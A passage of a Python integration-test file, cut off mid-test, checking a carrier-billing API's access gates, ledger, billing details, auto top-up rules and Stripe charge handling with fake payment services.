"""Integration tests for carrier-owner billing (balance / topup / ledger)."""

import re
from datetime import UTC, datetime
from io import BytesIO
from unittest.mock import ANY, AsyncMock, MagicMock, patch

import pytest
import stripe
from fleetmule_core.models.billing import LedgerEntryType, Topup, TopupStatus
from fleetmule_core.models.carrier import Carrier as Client
from fleetmule_core.models.carrier_role import CarrierRole
from fleetmule_core.models.user import SystemRoleEnum, User
from fleetmule_core.models.user_carrier_role import UserCarrierRole
from fleetmule_core.services.billing import balance_service
from fleetmule_core.services.email_templates import BRANDED_FOOTER_MARKER
from httpx import AsyncClient
from openpyxl import load_workbook
from sqlmodel import select
from sqlmodel.ext.asyncio.session import AsyncSession

from src.core.security import get_password_hash
from src.services import billing_export
from tests.conftest import give_carrier_access

pytestmark = pytest.mark.asyncio


async def _statement_html(
    client: AsyncClient, token: str, monkeypatch, *, params: dict
) -> str:
    """Download a ledger PDF and return the statement HTML it was rendered from.

    Asserting on the HTML rather than the PDF bytes keeps the statement's figures
    checkable without a PDF text extractor.
    """
    captured: dict[str, str] = {}
    render = billing_export.render_statement_html

    def _capture(*args, **kwargs) -> str:
        captured["html"] = render(*args, **kwargs)
        return captured["html"]

    monkeypatch.setattr(billing_export, "render_statement_html", _capture)
    res = await client.get(
        "/api/v1/users/me/billing/ledger/export",
        headers={"Authorization": f"Bearer {token}"},
        params=params,
    )
    assert res.status_code == 200
    assert res.content[:5] == b"%PDF-"
    return captured["html"]


def _meta_value(html: str, label: str) -> str:
    """Read one label/value row out of the statement's metadata block."""
    marker = f"<td class='label'>{label}</td><td>"
    assert marker in html, f"{label!r} not in statement metadata"
    return html.split(marker, 1)[1].split("</td>", 1)[0]


async def _make_carrier(db: AsyncSession, usdot: str = "9990001") -> Client:
    carrier = Client(
        name="Billing Carrier", usdot_number=usdot, driver_count=0, vehicle_count=0
    )
    await carrier.save(db)
    return carrier


async def _make_user(db: AsyncSession, email: str) -> User:
    user = User(
        email=email,
        first_name="Member",
        last_name="User",
        hashed_password=get_password_hash("member_password_123"),
        role=SystemRoleEnum.user,
        is_active=True,
    )
    await user.save(db)
    return user


async def _assign_carrier_role(
    db: AsyncSession, user: User, carrier_id: int, role_name: str
) -> None:
    """Directly assign a built-in carrier role (``carrier_id IS NULL`` row)."""
    role = (
        await db.exec(
            select(CarrierRole).where(
                CarrierRole.name == role_name,
                CarrierRole.carrier_id.is_(None),
            )
        )
    ).first()
    assert role is not None, f"built-in role {role_name!r} not seeded"
    await UserCarrierRole(
        user_id=user.id, carrier_id=carrier_id, carrier_role_id=role.id
    ).save(db)


class TestBalanceAccess:
    async def test_non_owner_gets_403(self, client: AsyncClient, test_token: str):
        # test_user has no carrier_owner role.
        res = await client.get(
            "/api/v1/users/me/billing/balance",
            headers={"Authorization": f"Bearer {test_token}"},
        )
        assert res.status_code == 403

    async def test_owner_gets_zero_balance(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        carrier = await _make_carrier(db)
        await give_carrier_access(db, test_user, carrier)

        res = await client.get(
            "/api/v1/users/me/billing/balance",
            headers={"Authorization": f"Bearer {test_token}"},
        )
        assert res.status_code == 200
        body = res.json()
        assert body["balance_cents"] == 0
        assert body["min_topup_cents"] == 5000


class TestBillingAccessAfterCarrierSoftDelete:
    """Once an owner's carrier is soft-deleted, the billing gate must stop
    resolving them as an owner so the billing surface is hidden (403). The
    ``carrier_owner`` role row survives soft-delete, so without a
    ``deleted_at`` filter in the owner resolution the owner would keep
    reaching billing for a carrier that no longer exists."""

    async def test_billing_403_after_owners_only_carrier_deleted(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        carrier = await _make_carrier(db, usdot="9990500")
        await give_carrier_access(db, test_user, carrier)

        # Owner with a live carrier reaches the billing surface.
        ok = await client.get(
            "/api/v1/users/me/billing/balance",
            headers={"Authorization": f"Bearer {test_token}"},
        )
        assert ok.status_code == 200

        # Soft-delete the carrier (mirrors DELETE /carriers/{id}).
        carrier.deleted_at = datetime.now(UTC)
        await carrier.save(db)

        # The gate no longer resolves an owner → billing surface is hidden.
        gone = await client.get(
            "/api/v1/users/me/billing/balance",
            headers={"Authorization": f"Bearer {test_token}"},
        )
        assert gone.status_code == 403

    async def test_billing_still_accessible_when_another_carrier_remains(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        # Owner of two carriers; deleting one must NOT hide billing — the
        # account is owner-level and still backs the surviving carrier.
        c1 = await _make_carrier(db, usdot="9990501")
        c2 = await _make_carrier(db, usdot="9990502")
        await give_carrier_access(db, test_user, c1)
        await give_carrier_access(db, test_user, c2)

        c1.deleted_at = datetime.now(UTC)
        await c1.save(db)

        res = await client.get(
            "/api/v1/users/me/billing/balance",
            headers={"Authorization": f"Bearer {test_token}"},
        )
        assert res.status_code == 200


class TestBillingManagerAccess:
    """Delegated billing access: owner, or a member holding BOTH the
    ``carrier_admin`` and ``billing_manager`` roles, may reach the billing
    surface; a member holding only one of the two roles is 403'd."""

    async def _owner_and_carrier(self, db: AsyncSession, usdot: str):
        owner = await _make_user(db, f"owner{usdot}@example.com")
        carrier = await _make_carrier(db, usdot)
        await give_carrier_access(db, owner, carrier)  # owner + owner_id
        return owner, carrier

    async def test_admin_plus_billing_manager_resolves_to_owner_balance(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        owner, carrier = await self._owner_and_carrier(db, "9990100")
        # Seed some balance on the OWNER account so we can prove the member's
        # request reads the owner's balance, not a fresh empty one of their own.
        await balance_service.get_or_create_account(db, owner)
        await balance_service.credit(
            db,
            owner.id,
            amount_cents=4200,
            entry_type=LedgerEntryType.topup,
            description="seed",
        )
        # test_user (a non-owner) is granted both roles on the owner's carrier.
        await _assign_carrier_role(db, test_user, carrier.id, "carrier_admin")
        await _assign_carrier_role(db, test_user, carrier.id, "billing_manager")

        res = await client.get(
            "/api/v1/users/me/billing/balance",
            headers={"Authorization": f"Bearer {test_token}"},
        )
        assert res.status_code == 200
        assert res.json()["balance_cents"] == 4200

    async def test_billing_manager_only_gets_403(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        _, carrier = await self._owner_and_carrier(db, "9990101")
        await _assign_carrier_role(db, test_user, carrier.id, "billing_manager")

        res = await client.get(
            "/api/v1/users/me/billing/balance",
            headers={"Authorization": f"Bearer {test_token}"},
        )
        assert res.status_code == 403

    async def test_carrier_admin_only_gets_403(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        _, carrier = await self._owner_and_carrier(db, "9990102")
        await _assign_carrier_role(db, test_user, carrier.id, "carrier_admin")

        res = await client.get(
            "/api/v1/users/me/billing/balance",
            headers={"Authorization": f"Bearer {test_token}"},
        )
        assert res.status_code == 403

    async def test_two_roles_on_different_carriers_gets_403(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        # The roles must be held together on the SAME carrier — admin on one and
        # billing_manager on another must not qualify.
        _, carrier_a = await self._owner_and_carrier(db, "9990103")
        _, carrier_b = await self._owner_and_carrier(db, "9990104")
        await _assign_carrier_role(db, test_user, carrier_a.id, "carrier_admin")
        await _assign_carrier_role(db, test_user, carrier_b.id, "billing_manager")

        res = await client.get(
            "/api/v1/users/me/billing/balance",
            headers={"Authorization": f"Bearer {test_token}"},
        )
        assert res.status_code == 403


class TestTopupValidation:
    async def test_topup_below_minimum_rejected(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        carrier = await _make_carrier(db, usdot="9990002")
        await give_carrier_access(db, test_user, carrier)

        res = await client.post(
            "/api/v1/users/me/billing/topup",
            headers={"Authorization": f"Bearer {test_token}"},
            json={"amount_cents": 1000, "payment_method_id": "pm_test"},
        )
        assert res.status_code == 422


class TestLedgerAndBalance:
    async def test_debit_goes_negative_and_appears_in_ledger(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        carrier = await _make_carrier(db, usdot="9990003")
        await give_carrier_access(db, test_user, carrier)

        # Owner resolves to test_user; a PSP debit larger than the (zero)
        # balance must be allowed and leave a negative balance.
        owner = await balance_service.resolve_billing_owner(db, carrier.id)
        assert owner is not None and owner.id == test_user.id

        await balance_service.debit(
            db,
            owner.id,
            10000,
            entry_type=LedgerEntryType.psp,
            description="PSP screening",
            carrier_id=carrier.id,
        )

        res = await client.get(
            "/api/v1/users/me/billing/balance",
            headers={"Authorization": f"Bearer {test_token}"},
        )
        assert res.status_code == 200
        assert res.json()["balance_cents"] == -10000

        ledger = await client.get(
            "/api/v1/users/me/billing/ledger",
            headers={"Authorization": f"Bearer {test_token}"},
        )
        assert ledger.status_code == 200
        items = ledger.json()["items"]
        assert len(items) == 1
        assert items[0]["entry_type"] == "psp"
        assert items[0]["amount_cents"] == -10000
        assert items[0]["balance_after_cents"] == -10000


class TestBillingDetails:
    _VALID = {
        "name": "Asrorbek Arabjanov",
        "address_line1": "942 Rose Blossom Drive",
        "city": "Cupertino",
        "state": "California",
        "postal_code": "95014",
        "country": "United States",
        "email": "arabjnv@alumni.stanford.edu",
    }

    async def _owner(self, db, user, usdot):
        carrier = await _make_carrier(db, usdot=usdot)
        await give_carrier_access(db, user, carrier)

    async def test_get_unsaved_returns_profile_prefill(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        await self._owner(db, test_user, "9990010")
        res = await client.get(
            "/api/v1/users/me/billing/billing-details",
            headers={"Authorization": f"Bearer {test_token}"},
        )
        assert res.status_code == 200
        body = res.json()
        assert body["is_saved"] is False
        assert body["email"] == test_user.email
        assert body["country"] == "United States"

    async def test_put_then_get_roundtrips_saved_details(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        await self._owner(db, test_user, "9990011")
        headers = {"Authorization": f"Bearer {test_token}"}

        put = await client.put(
            "/api/v1/users/me/billing/billing-details",
            headers=headers,
            json=self._VALID,
        )
        assert put.status_code == 200
        assert put.json()["is_saved"] is True

        got = await client.get(
            "/api/v1/users/me/billing/billing-details", headers=headers
        )
        assert got.status_code == 200
        body = got.json()
        assert body["is_saved"] is True
        assert body["name"] == self._VALID["name"]
        assert body["city"] == "Cupertino"

    async def test_put_missing_required_field_rejected(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        await self._owner(db, test_user, "9990012")
        bad = {k: v for k, v in self._VALID.items() if k != "postal_code"}
        res = await client.put(
            "/api/v1/users/me/billing/billing-details",
            headers={"Authorization": f"Bearer {test_token}"},
            json=bad,
        )
        assert res.status_code == 422

    async def test_put_blank_name_rejected(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        await self._owner(db, test_user, "9990013")
        res = await client.put(
            "/api/v1/users/me/billing/billing-details",
            headers={"Authorization": f"Bearer {test_token}"},
            json={**self._VALID, "name": "   "},
        )
        assert res.status_code == 422


class TestAutoTopupConfig:
    """The GET/PUT /auto-topup configuration endpoints."""

    async def _owner(self, db, user, usdot):
        carrier = await _make_carrier(db, usdot=usdot)
        await give_carrier_access(db, user, carrier)

    async def test_get_defaults_disabled(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        await self._owner(db, test_user, "9990020")
        res = await client.get(
            "/api/v1/users/me/billing/auto-topup",
            headers={"Authorization": f"Bearer {test_token}"},
        )
        assert res.status_code == 200
        body = res.json()
        assert body["enabled"] is False
        assert body["is_active"] is False
        assert body["min_topup_cents"] == 5000

    async def test_enable_missing_amount_rejected(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        await self._owner(db, test_user, "9990021")
        res = await client.put(
            "/api/v1/users/me/billing/auto-topup",
            headers={"Authorization": f"Bearer {test_token}"},
            json={"enabled": True, "threshold_cents": 2000},
        )
        assert res.status_code == 422

    async def test_enable_amount_below_minimum_rejected(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        await self._owner(db, test_user, "9990022")
        res = await client.put(
            "/api/v1/users/me/billing/auto-topup",
            headers={"Authorization": f"Bearer {test_token}"},
            json={
                "enabled": True,
                "threshold_cents": 2000,
                "amount_cents": 1000,
                "payment_method_id": "pm_test",
            },
        )
        assert res.status_code == 422

    async def test_disabled_save_persists_values(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        # Saving while disabled is allowed and round-trips the stored config.
        await self._owner(db, test_user, "9990023")
        headers = {"Authorization": f"Bearer {test_token}"}
        put = await client.put(
            "/api/v1/users/me/billing/auto-topup",
            headers=headers,
            json={
                "enabled": False,
                "threshold_cents": 2000,
                "amount_cents": 10000,
                "payment_method_id": None,
            },
        )
        assert put.status_code == 200
        body = put.json()
        assert body["enabled"] is False
        assert body["threshold_cents"] == 2000
        assert body["amount_cents"] == 10000
        assert body["is_active"] is False

    async def test_turning_off_works_whatever_is_left_in_the_fields(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        """ENG-1135: the card sends its fields along with the switch. A
        half-typed amount used to be refused, which left auto top-up on while
        the switch showed off."""
        await self._owner(db, test_user, "9990024")
        account = await balance_service.get_or_create_account(db, test_user)
        account.auto_topup_enabled = True
        account.auto_topup_threshold_cents = 2000
        account.auto_topup_amount_cents = 10000
        account.auto_topup_payment_method_id = "pm_saved"
        await account.save(db)

        put = await client.put(
            "/api/v1/users/me/billing/auto-topup",
            headers={"Authorization": f"Bearer {test_token}"},
            json={
                "enabled": False,
                "threshold_cents": -500,
                "amount_cents": 0,
                "payment_method_id": "pm_saved",
            },
        )

        assert put.status_code == 200
        body = put.json()
        assert body["enabled"] is False
        assert body["is_active"] is False
        # The unusable numbers are dropped rather than stored.
        assert body["threshold_cents"] is None
        assert body["amount_cents"] is None
        await db.refresh(account)
        assert account.auto_topup_enabled is False

    async def test_the_same_numbers_are_still_refused_when_turning_on(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        await self._owner(db, test_user, "9990025")

        put = await client.put(
            "/api/v1/users/me/billing/auto-topup",
            headers={"Authorization": f"Bearer {test_token}"},
            json={
                "enabled": True,
                "threshold_cents": -500,
                "amount_cents": 10000,
                "payment_method_id": "pm_saved",
            },
        )

        assert put.status_code == 422


class _FakeIntent:
    def __init__(self, intent_id: str, status: str = "succeeded"):
        self.id = intent_id
        self.status = status


class _FakeStripe:
    """Minimal stand-in for the Stripe service used by auto top-up."""

    configured = True

    def __init__(self):
        self.intents: list[dict] = []

    def get_payment_method(self, pm_id):  # noqa: D401
        return {"brand": "visa", "last4": "4242"}

    def create_payment_intent(self, **kwargs):
        self.intents.append(kwargs)
        return _FakeIntent("pi_auto_test")


class TestAutoTopupTrigger:
    async def test_trigger_charges_and_credits_balance(
        self, db: AsyncSession, test_user, monkeypatch
    ):
        from src.services import billing_service

        carrier = await _make_carrier(db, usdot="9990030")
        await give_carrier_access(db, test_user, carrier)

        # Configure auto top-up directly on the account (with a Stripe customer
        # so the charge path runs) and drop the balance below the threshold.
        account = await balance_service.get_or_create_account(db, test_user)
        account.stripe_customer_id = "cus_test"
        account.auto_topup_enabled = True
        account.auto_topup_threshold_cents = 2000
        account.auto_topup_amount_cents = 10000
        account.auto_topup_payment_method_id = "pm_saved"
        await account.save(db)

        await balance_service.debit(
            db,
            test_user.id,
            5000,
            entry_type=LedgerEntryType.psp,
            description="PSP screening",
            carrier_id=carrier.id,
        )
        assert (
            await balance_service.get_account(db, test_user.id)
        ).balance_cents == -5000

        monkeypatch.setattr(
            billing_service, "get_stripe_service", lambda: _FakeStripe()
        )

        topup = await billing_service.maybe_trigger_auto_topup(db, test_user.id)

        assert topup is not None
        assert topup.is_auto is True
        assert topup.status == TopupStatus.succeeded
        # -5000 + 10000 auto top-up = 5000.
        refreshed = await balance_service.get_account(db, test_user.id)
        assert refreshed.balance_cents == 5000
        assert refreshed.auto_topup_last_error is None

    async def test_trigger_charge_is_idempotent_and_not_repeated(
        self, db: AsyncSession, test_user, monkeypatch
    ):
        """The off-session charge carries the top-up's key, and a second
        screening right behind the first finds the attempt already stamped."""
        from src.services import billing_service

        carrier = await _make_carrier(db, usdot="9990035")
        await give_carrier_access(db, test_user, carrier)
        account = await balance_service.get_or_create_account(db, test_user)
        account.stripe_customer_id = "cus_test"
        account.auto_topup_enabled = True
        account.auto_topup_threshold_cents = 50_000
        account.auto_topup_amount_cents = 10_000
        account.auto_topup_payment_method_id = "pm_saved"
        await account.save(db)
        fake = _FakeStripe()
        monkeypatch.setattr(billing_service, "get_stripe_service", lambda: fake)

        first = await billing_service.maybe_trigger_auto_topup(db, test_user.id)
        # Still under the threshold, so only the stamp stops a second charge.
        second = await billing_service.maybe_trigger_auto_topup(db, test_user.id)

        assert first is not None and second is None
        assert len(fake.intents) == 1
        assert fake.intents[0][
            "idempotency_key"
        ] == billing_service.topup_idempotency_key(first)

    async def test_trigger_skips_when_above_threshold(
        self, db: AsyncSession, test_user, monkeypatch
    ):
        from src.services import billing_service

        carrier = await _make_carrier(db, usdot="9990031")
        await give_carrier_access(db, test_user, carrier)

        account = await balance_service.get_or_create_account(db, test_user)
        account.stripe_customer_id = "cus_test"
        account.auto_topup_enabled = True
        account.auto_topup_threshold_cents = 2000
        account.auto_topup_amount_cents = 10000
        account.auto_topup_payment_method_id = "pm_saved"
        await account.save(db)

        # Fund the balance above the threshold so the rule must NOT fire.
        await balance_service.credit(db, test_user.id, 5000, description="seed funds")

        monkeypatch.setattr(
            billing_service, "get_stripe_service", lambda: _FakeStripe()
        )

        topup = await billing_service.maybe_trigger_auto_topup(db, test_user.id)
        assert topup is None

    async def test_trigger_throttled_within_cooldown(
        self, db: AsyncSession, test_user, monkeypatch
    ):
        """A recent attempt inside the cooldown window suppresses a re-charge."""
        from datetime import UTC, datetime

        from src.services import billing_service

        carrier = await _make_carrier(db, usdot="9990032")
        await give_carrier_access(db, test_user, carrier)

        account = await balance_service.get_or_create_account(db, test_user)
        account.stripe_customer_id = "cus_test"
        account.auto_topup_enabled = True
        account.auto_topup_threshold_cents = 2000
        account.auto_topup_amount_cents = 10000
        account.auto_topup_payment_method_id = "pm_saved"
        # Last attempt just happened — inside AUTO_TOPUP_COOLDOWN_SECONDS.
        account.auto_topup_last_attempt_at = datetime.now(UTC)
        await account.save(db)

        await balance_service.debit(
            db,
            test_user.id,
            5000,
            entry_type=LedgerEntryType.psp,
            description="PSP screening",
            carrier_id=carrier.id,
        )

        # Fail loudly if the throttle is skipped and a charge is attempted.
        def _boom():
            raise AssertionError("stripe should not be called while throttled")

        monkeypatch.setattr(billing_service, "get_stripe_service", _boom)

        topup = await billing_service.maybe_trigger_auto_topup(db, test_user.id)
        assert topup is None

    async def test_trigger_card_declined_records_last_error(
        self, db: AsyncSession, test_user, monkeypatch
    ):
        """A declined off-session charge records last_error and doesn't credit."""
        from src.services import billing_service

        carrier = await _make_carrier(db, usdot="9990033")
        await give_carrier_access(db, test_user, carrier)

        account = await balance_service.get_or_create_account(db, test_user)
        account.stripe_customer_id = "cus_test"
        account.auto_topup_enabled = True
        account.auto_topup_threshold_cents = 2000
        account.auto_topup_amount_cents = 10000
        account.auto_topup_payment_method_id = "pm_saved"
        await account.save(db)

        await balance_service.debit(
            db,
            test_user.id,
            5000,
            entry_type=LedgerEntryType.psp,
            description="PSP screening",
            carrier_id=carrier.id,
        )

        monkeypatch.setattr(
            billing_service, "get_stripe_service", lambda: _DecliningStripe()
        )

        topup = await billing_service.maybe_trigger_auto_topup(db, test_user.id)
        assert topup is None

        refreshed = await balance_service.get_account(db, test_user.id)
        # Balance is untouched by a failed charge and the error is surfaced.
        assert refreshed.balance_cents == -5000
        assert refreshed.auto_topup_last_error is not None

    async def test_a_failed_auto_topup_is_emailed_to_everyone_who_manages_billing(
        self, db: AsyncSession, test_user, monkeypatch
    ):
        """ENG-1135: the only trace of a failed auto top-up was an error line
        on the settings card. The owner heard first from the delinquency
        notice."""
        from src.services import billing_service

        carrier = await _make_carrier(db, usdot="9990036")
        await give_carrier_access(db, test_user, carrier)
        delegate = await _make_user(db, "auto-topup-delegate@example.com")
        await _assign_carrier_role(db, delegate, carrier.id, "carrier_admin")
        await _assign_carrier_role(db, delegate, carrier.id, "billing_manager")
        account = await balance_service.get_or_create_account(db, test_user)
        account.stripe_customer_id = "cus_test"
        account.auto_topup_enabled = True
        account.auto_topup_threshold_cents = 2000
        account.auto_topup_amount_cents = 10000
        account.auto_topup_payment_method_id = "pm_saved"
        await account.save(db)
        monkeypatch.setattr(
            billing_service, "get_stripe_service", lambda: _DecliningStripe()
        )
        mock_email = MagicMock()
        mock_email.get_inbox = MagicMock(return_value="notifications@fleetmule.com")
        mock_email._send_email_raw = MagicMock(return_value=True)
        monkeypatch.setattr(billing_service, "get_email_service", lambda: mock_email)

        topup = await billing_service.maybe_trigger_auto_topup(db, test_user.id)

        assert topup is None
        sent = [c.kwargs for c in mock_email._send_email_raw.call_args_list]
        assert {c["to"] for c in sent} == {test_user.email, delegate.email}
        first = sent[0]
        assert first["subject"] == (
            "Action needed: auto top-up could not charge your card"
        )
        assert "$100.00" in first["html"]
        assert "Your card was declined." in first["html"]
        assert BRANDED_FOOTER_MARKER in first["html"]
        assert first["unsubscribable"] is False
        # One email a day per person, however many attempts fail.
        assert first["idempotency_key"].startswith("auto-topup-failed:")


# ---------------------------------------------------------------------------
# Configurable Stripe stand-ins for the topup endpoint tests
# ---------------------------------------------------------------------------
class _DecliningStripe:
    """Stripe stand-in whose charge always raises a CardError."""

    configured = True

    def get_payment_method(self, pm_id):
        return {"brand": "visa", "last4": "0341"}

    def create_payment_intent(self, **kwargs):
        raise stripe.CardError(
            "Your card was declined.", param="number", code="card_declined"
        )


class _EndpointStripe:
    """Configurable stand-in for the Stripe service used by the topup endpoint.

    Patches over both the endpoint's and core's ``get_stripe_service`` so no
    real Stripe calls happen (this test env has live test keys).
    """

    configured = True

    def __init__(
        self,
        *,
        intent_status="succeeded",
        charge_error=None,
        methods=None,
        stripe_record=None,
        lookup_error=None,
    ):
        self._intent_status = intent_status
        self._charge_error = charge_error
        self._methods = methods if methods is not None else []
        # What Stripe has on file for an earlier top-up, as reconciliation sees
        # it: ``{id, status, amount, metadata, error}``, or None for no charge.
        self._stripe_record = stripe_record
        self._lookup_error = lookup_error
        self.detached: list[str] = []
        self.intents: list[dict] = []
        self.lookups: list[tuple] = []

    def ensure_customer(self, **kwargs):
        return "cus_endpoint"

    def get_payment_method(self, pm_id):
        return {"brand": "visa", "last4": "4242"}

    def list_payment_methods(self, customer_id):
        return self._methods

    def create_payment_intent(self, **kwargs):
        self.intents.append(kwargs)
        if self._charge_error is not None:
            raise self._charge_error
        return _FakeIntent("pi_endpoint_test", self._intent_status)

    def detach_payment_method(self, pm_id):
        self.detached.append(pm_id)

    def get_payment_intent(self, payment_intent_id):
        self.lookups.append(("get", payment_intent_id))
        if self._lookup_error is not None:
            raise self._lookup_error
        return self._stripe_record

    def find_topup_payment_intent(self, *, customer_id, topup_id, created_after=None):
        self.lookups.append(("find", customer_id, topup_id))
        if self._lookup_error is not None:
            raise self._lookup_error
        return self._stripe_record


def _patch_stripe(monkeypatch, fake) -> None:
    """Point the endpoint, the billing service and core at *fake* so no real
    Stripe calls run."""
    import fleetmule_core.integrations.stripe as core_stripe

    from src.api.v1.endpoints import billing as billing_ep
    from src.services import billing_service

    monkeypatch.setattr(billing_ep, "get_stripe_service", lambda: fake)
    monkeypatch.setattr(billing_service, "get_stripe_service", lambda: fake)
    monkeypatch.setattr(core_stripe, "get_stripe_service", lambda: fake)


async def _stale_pending_topup(
    db: AsyncSession, user_id: int, *, age_seconds: int, **fields
) -> Topup:
    """A top-up left ``pending`` by a request that ended *age_seconds* ago."""
    from datetime import timedelta

    topup = Topup(
        user_id=user_id, status=TopupStatus.pending, created_by=user_id, **fields
    )
    await topup.save(db)
    topup.created_at = datetime.now(UTC) - timedelta(seconds=age_seconds)
    await topup.save(db)
    return topup


class TestTopupCharge:
    """POST /topup — the server-side charge + credit flow."""

    async def _owner(self, db, user, usdot):
        carrier = await _make_carrier(db, usdot=usdot)
        await give_carrier_access(db, user, carrier)

    async def test_successful_topup_credits_balance(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token, monkeypatch
    ):
        await self._owner(db, test_user, "9990040")
        _patch_stripe(monkeypatch, _EndpointStripe(intent_status="succeeded"))
        headers = {"Authorization": f"Bearer {test_token}"}

        res = await client.post(
            "/api/v1/users/me/billing/topup",
            headers=headers,
            json={"amount_cents": 5000, "payment_method_id": "pm_card"},
        )
        assert res.status_code == 201
        body = res.json()
        assert body["status"] == TopupStatus.succeeded
        assert body["amount_cents"] == 5000
        assert body["is_auto"] is False
        assert body["card_last4"] == "4242"

        # Balance credited exactly once.
        balance = await client.get("/api/v1/users/me/billing/balance", headers=headers)
        assert balance.json()["balance_cents"] == 5000

        # A topup ledger entry and a history row now exist.
        ledger = await client.get("/api/v1/users/me/billing/ledger", headers=headers)
        entries = ledger.json()["items"]
        assert [e["entry_type"] for e in entries] == ["topup"]
        assert entries[0]["amount_cents"] == 5000

        history = await client.get("/api/v1/users/me/billing/topups", headers=headers)
        assert history.json()["total"] == 1

    async def test_second_topup_while_one_is_at_stripe_is_refused(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token, monkeypatch
    ):
        """A double click, or two people paying at once, must not charge twice:
        the first request's pending row is what the second one finds (ENG-1121)."""
        await self._owner(db, test_user, "9990046")
        fake = _EndpointStripe(intent_status="succeeded")
        _patch_stripe(monkeypatch, fake)
        await Topup(
            user_id=test_user.id,
            amount_cents=5000,
            status=TopupStatus.pending,
            created_by=test_user.id,
        ).save(db)
        headers = {"Authorization": f"Bearer {test_token}"}

        res = await client.post(
            "/api/v1/users/me/billing/topup",
            headers=headers,
            json={"amount_cents": 5000, "payment_method_id": "pm_card"},
        )

        assert res.status_code == 409
        assert "already being processed" in res.json()["detail"]
        assert fake.intents == []  # the card was not charged
        balance = await client.get("/api/v1/users/me/billing/balance", headers=headers)
        assert balance.json()["balance_cents"] == 0

    async def test_abandoned_pending_topup_stops_blocking(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token, monkeypatch
    ):
        """A top-up left pending by a request that died does not lock the
        account out for good — only for the in-flight window."""
        from datetime import timedelta

        from src.core.billing_constants import TOPUP_IN_FLIGHT_SECONDS

        await self._owner(db, test_user, "9990047")
        _patch_stripe(monkeypatch, _EndpointStripe(intent_status="succeeded"))
        stale = Topup(
            user_id=test_user.id,
            amount_cents=5000,
            status=TopupStatus.pending,
            created_by=test_user.id,
        )
        await stale.save(db)
        stale.created_at = datetime.now(UTC) - timedelta(
            seconds=TOPUP_IN_FLIGHT_SECONDS + 5
        )
        await stale.save(db)
        headers = {"Authorization": f"Bearer {test_token}"}

        res = await client.post(
            "/api/v1/users/me/billing/topup",
            headers=headers,
            json={"amount_cents": 5000, "payment_method_id": "pm_card"},
        )

        assert res.status_code == 201

    async def test_an_auto_topup_in_flight_does_not_block_a_manual_one(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token, monkeypatch
    ):
        await self._owner(db, test_user, "9990048")
        _patch_stripe(monkeypatch, _EndpointStripe(intent_status="succeeded"))
        await Topup(
            user_id=test_user.id,
            amount_cents=5000,
            status=TopupStatus.pending,
            is_auto=True,
        ).save(db)

        res = await client.post(
            "/api/v1/users/me/billing/topup",
            headers={"Authorization": f"Bearer {test_token}"},
            json={"amount_cents": 5000, "payment_method_id": "pm_card"},
        )

        assert res.status_code == 201

    async def test_charge_carries_the_topups_idempotency_key(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token, monkeypatch
    ):
        from src.services import billing_service

        await self._owner(db, test_user, "9990049")
        fake = _EndpointStripe(intent_status="succeeded")
        _patch_stripe(monkeypatch, fake)

        res = await client.post(
            "/api/v1/users/me/billing/topup",
            headers={"Authorization": f"Bearer {test_token}"},
            json={"amount_cents": 5000, "payment_method_id": "pm_card"},
        )

        assert res.status_code == 201
        topup = await Topup.find(db, res.json()["id"])
        key = fake.intents[0]["idempotency_key"]
        assert key == billing_service.topup_idempotency_key(topup)
        assert key.startswith(f"topup-{topup.id}-")

    async def test_lost_connection_leaves_the_topup_pending(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token, monkeypatch
    ):
        """A connection error does not say the charge failed — Stripe may have
        taken the money. Calling it failed would invite a second payment
        (ENG-1122)."""
        await self._owner(db, test_user, "9990050")
        fake = _EndpointStripe(charge_error=stripe.APIConnectionError("reset by peer"))
        _patch_stripe(monkeypatch, fake)
        headers = {"Authorization": f"Bearer {test_token}"}

        res = await client.post(
            "/api/v1/users/me/billing/topup",
            headers=headers,
            json={"amount_cents": 5000, "payment_method_id": "pm_card"},
        )

        assert res.status_code == 502
        assert "could not confirm" in res.json()["detail"]
        history = await client.get("/api/v1/users/me/billing/topups", headers=headers)
        assert [t["status"] for t in history.json()["items"]] == [TopupStatus.pending]

        # ...and while it is unresolved, an immediate retry is refused.
        retry = await client.post(
            "/api/v1/users/me/billing/topup",
            headers=headers,
            json={"amount_cents": 5000, "payment_method_id": "pm_card"},
        )
        assert retry.status_code == 409
        assert len(fake.intents) == 1

    async def test_a_refused_request_is_still_a_failure(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token, monkeypatch
    ):
        await self._owner(db, test_user, "9990051")
        _patch_stripe(
            monkeypatch,
            _EndpointStripe(
                charge_error=stripe.InvalidRequestError("No such customer", "customer")
            ),
        )
        headers = {"Authorization": f"Bearer {test_token}"}

        res = await client.post(
            "/api/v1/users/me/billing/topup",
            headers=headers,
            json={"amount_cents": 5000, "payment_method_id": "pm_card"},
        )

        assert res.status_code == 502
        assert res.json()["detail"] == "Payment processing failed"
        history = await client.get("/api/v1/users/me/billing/topups", headers=headers)
        assert [t["status"] for t in history.json()["items"]] == [TopupStatus.failed]

    async def test_a_payment_still_processing_stays_pending(
